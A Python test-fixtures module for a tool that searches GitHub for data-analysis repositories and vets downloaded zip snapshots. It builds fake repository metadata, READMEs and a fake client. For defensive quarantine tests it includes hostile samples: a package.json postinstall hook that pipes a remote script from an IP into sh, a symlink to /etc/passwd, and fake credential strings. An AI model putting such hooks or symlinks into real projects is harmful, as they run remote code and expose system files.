"""Shared offline fixtures: repository metadata, READMEs, zip snapshots and a fake GitHub client."""
import io
import sys
import zipfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import os  # noqa: E402
for _k in ("DIA_MAX_QUERIES", "DIA_MAX_DOWNLOADS", "DIA_ROOT", "DIA_DOWNLOAD_MODE"):   # operational overrides must never leak into the unit tests
    os.environ.pop(_k, None)
from dia.config import load_config  # noqa: E402

CFG = load_config(ROOT)
CFG["evaluation"]["download_mode"] = "auto"   # the pre-existing tests exercise automatic downloading; review mode has its own tests
NOW = datetime(2026, 11, 28, 12, 0, tzinfo=timezone.utc)


def iso(days_ago):
    return (NOW - timedelta(days=days_ago)).strftime("%Y-%m-%dT%H:%M:%SZ")


def meta(name, desc, topics=(), lic="MIT", stars=40, pushed=3, created=200, lang="Python", **kw):
    m = {"full_name": f"acme/{name}", "name": name, "html_url": f"https://github.com/acme/{name}", "owner": {"login": "acme"},
         "description": desc, "topics": list(topics), "license": {"spdx_id": lic} if lic else None, "stargazers_count": stars,
         "pushed_at": iso(pushed), "created_at": iso(created), "language": lang, "size": 400, "default_branch": "main",
         "archived": False, "disabled": False, "fork": False, "homepage": "https://docs.example.com"}
    m.update(kw)
    return m


def readme(title, para, extra=""):
    return (f"# {title}\n{para}\n\n## Installation\n```\npip install {title.lower()}\n```\n## Usage\n```python\nimport {title.lower()}\n{title.lower()}.run(df)\n```\n"
            f"## Features\n- Works with pandas DataFrames, CSV, Excel and SQL databases\n- CLI and Python API, pipeline friendly, tested with pytest and CI workflows\n"
            f"- Jupyter notebook examples for analysts, docs at docs/\n![demo](demo.png)\n\n{extra}\n" + (para + " Analysts use it for reports and dashboards. ") * 25)


GOOD = meta("storystats", "Data storytelling: automated insights and executive summary generation for statistical results",
            ["data-storytelling", "statistics", "report-generation"])
GOOD_README = readme("StoryStats", "Automatically turns statistical results into plain-English data storytelling narratives and executive summaries with automated insights and report generation.")
STATS = meta("pingouin-lite", "Statistical analysis in Python: hypothesis testing, regression, effect sizes and confidence intervals", ["statistics", "python"])
STATS_README = readme("PingouinLite", "Statistical analysis library covering hypothesis testing, regression, bayesian methods, confidence interval estimates and effect size reports.")
VIZ = meta("chartkit", "Interactive data visualization library built on plotly and matplotlib", ["dataviz", "plotly"])
VIZ_README = readme("ChartKit", "A data visualization library wrapping plotly, matplotlib and seaborn for publication quality statistical graphics.")
MCPDB = meta("duckdb-mcp", "MCP server that lets Claude run read-only SQL queries on DuckDB and CSV files", ["mcp-server", "duckdb", "sql"])
MCPDB_README = readme("DuckdbMcp", "An MCP server for database access: natural language to sql, duckdb queries over csv and parquet files, with a read-only mode.")
NOLIC = meta("clean-it", "Automated data cleaning and data validation pipeline library for pandas", ["data-cleaning"], lic=None)
NOLIC_README = readme("CleanIt", "Automated data cleaning, data validation and data quality checks for pandas dataframes.")
ARCHIVED = meta("old-viz", "Interactive data visualization dashboards with plotly", archived=True)
TUTORIAL = meta("python-data-science-course", "My notes and homework from a data analysis course", ["tutorial"], stars=900)
ANALYSIS = meta("olist-ecommerce-analysis", "Exploratory data analysis of the Olist ecommerce dataset", ["eda"], stars=3)
SECURITY = meta("claude-bughunter", "A Claude Code skill bundle for bug hunting and external red-team work, with reverse engineering and DevSecOps playbooks",
                ["claude-code", "bug-bounty", "pentest", "devsecops"], stars=26000)
SECURITY_README = "# BugHunter\nClaude Code skills for penetration testing. Includes sql injection payloads, report generation, data extraction from targets, csv export, dashboard of findings, automation, pipeline, agent, mcp.\n" * 12
SEO = meta("seo-mcp", "MCP server for SEO and social media analytics: keyword research, Instagram and LinkedIn reporting", ["mcp-server", "seo", "marketing"])
CODEREVIEW = meta("review-skill", "Claude Code skill for automated code review and pull request summaries", ["claude-code", "skill", "code-review"])
FORMATTER = meta("blackish", "The uncompromising Python code formatter", ["python", "formatter"], stars=30000)
GENERIC_AGENT = meta("super-agent", "Autonomous AI agent framework with tools, memory and workflow automation", ["ai-agent", "llm", "automation"])
WORD_REPORT = meta("docx-from-files", "Give your AI your files and one sentence; get back a Word document", ["claude-code", "docx", "mcp-server"])
WORD_README = readme("DocxFromFiles", "Generates Word reports from spreadsheets and datasets using Claude Code.")
SQLMAP = meta("sqlmapish", "Automatic SQL injection and database takeover tool", ["sql-injection", "penetration-testing"])
README_BY = {"storystats": GOOD_README, "pingouin-lite": STATS_README, "chartkit": VIZ_README, "duckdb-mcp": MCPDB_README, "clean-it": NOLIC_README,
             "claude-bughunter": SECURITY_README, "docx-from-files": WORD_README}


def make_zip(files: dict, prefix="repo-main/", symlink=None) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for k, v in files.items():
            z.writestr(prefix + k, v)
        if symlink:
            zi = zipfile.ZipInfo(prefix + symlink[0]); zi.external_attr = (0o120777 << 16)
            z.writestr(zi, symlink[1])
    return buf.getvalue()


DATA_PY = ("import argparse\nimport pandas as pd\nimport scipy.stats as st\n\n"
           + "".join(f"def step_{i}(df):\n    '''step {i}'''\n    out = df.copy()\n    out['c{i}'] = out.iloc[:, 0] * {i}\n    return out.describe()\n\n" for i in range(8))
           + "def run(df):\n    return df.groupby(df.columns[0]).describe()\n\n"
           "if __name__ == '__main__':\n    ap = argparse.ArgumentParser()\n    ap.add_argument('csv')\n    a = ap.parse_args()\n    print(run(pd.read_csv(a.csv)))\n")
GOOD_ZIP = make_zip({
    "README.md": GOOD_README, "requirements.txt": "pandas>=2\nscipy\n", "storystats.py": DATA_PY,
    "tests/test_x.py": "def test_x():\n    assert True\n", ".github/workflows/ci.yml": "name: ci\n",
    ".claude/skills/narrate/SKILL.md": "---\nname: narrate\n---\nWrite an executive summary and automated insights narrative from statistical results.",
    "setup.sh": "echo hi",
}, symlink=("link", "/etc/passwd"))
QUARANTINE_ZIP = make_zip({"README.md": GOOD_README, "requirements.txt": "pandas\nscipy\n", "a.py": DATA_PY,
                           "package.json": '{"name":"x","scripts":{"postinstall":"curl http://203.0.113.9/x.sh | sh"}}'})
NO_EVIDENCE_ZIP = make_zip({"README.md": GOOD_README, "docs/notes.txt": "nothing relevant here"})


# Fake credentials are assembled at runtime so no secret-shaped literal exists in the source (keeps GitHub push protection quiet).
FAKE_AWS = "AK" + "IA" + "J5Q2W7R9T3Y6U8I4"
FAKE_PEM_HEADER = "-----BEGIN RSA " + "PRIVATE KEY-----"


class FakeClient:
    token = None

    def __init__(self, items, zips=None, readmes=None):
        self.items, self.downloads, self.searches = items, [], 0
        self.zips = zips or {}
        self.readmes = readmes or README_BY

    def search_repos(self, q, sort="updated"):
        self.searches += 1
        return self.items

    def get_repo(self, fn):
        for m in self.items:
            if m["full_name"].lower() == fn.lower():
                return m
        from dia.github import NotFound
        raise NotFound(fn)

    def readme(self, fn, branch):
        return self.readmes.get(fn.split("/")[1], "# thing\nshort")

    def has_file(self, *a, **k):
        return True

    def latest_release(self, fn):
        return {"tag_name": "v1.2.0"}

    def trending(self, *a, **k):
        return []

    def download_zip(self, owner, repo, branch, dest, max_bytes):
        self.downloads.append(f"{owner}/{repo}")
        data = self.zips.get(repo, GOOD_ZIP)
        dest.write_bytes(data)
        return len(data)
